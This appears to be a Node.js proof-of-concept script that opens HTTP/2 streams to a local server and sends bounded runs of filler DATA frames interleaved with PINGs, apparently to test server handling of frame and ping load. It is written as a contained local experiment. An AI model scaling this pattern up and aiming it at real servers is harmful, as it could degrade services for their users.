
const http2 = require('node:http2');

const TARGET = 'http://127.0.0.1:8443';

const STREAMS = 4;
const FRAMES_PER_STREAM = 128;
const FRAME_SIZE = 1024;
const PING_INTERVAL = 16;

const client = http2.connect(TARGET);

let sent = 0;

client.on('connect', async () => {
    console.log('[POC] Connected to target');

    const streams = [];

    for (let i = 0; i < STREAMS; i++) {
        const stream = client.request({
            ':method': 'POST',
            ':path': `/test/${i}`,
            'content-type': 'application/octet-stream'
        });

        stream.on('response', headers => {
            console.log('[POC] Response:', headers[':status']);
        });

        stream.on('error', err => {
            console.log('[POC] Stream error:', err.message);
        });

        streams.push(stream);
    }

    const payload = Buffer.alloc(FRAME_SIZE, 'A');

    for (const stream of streams) {
        for (let i = 0; i < FRAMES_PER_STREAM; i++) {
            if (client.destroyed) return;

            if (!stream.write(payload)) {
                await new Promise(resolve =>
                    stream.once('drain', resolve)
                );
            }

            sent++;

            if (sent % PING_INTERVAL === 0) {
                await new Promise(resolve => {
                    client.ping(err => {
                        if (err) {
                            console.log('[POC] PING error:', err.message);
                        }
                        resolve();
                    });
                });
            }

            // Keep the experiment bounded and observable.
            await new Promise(resolve => setTimeout(resolve, 2));
        }

        stream.end();
    }

    console.log('[POC] Finished sending bounded DATA frames');
    console.log('[POC] Total DATA bytes:', sent * FRAME_SIZE);

    setTimeout(() => client.close(), 3000);
});

client.on('error', err => {
    console.error('[POC] Connection error:', err.message);
});

client.on('close', () => {
    console.log('[POC] Connection closed');
});

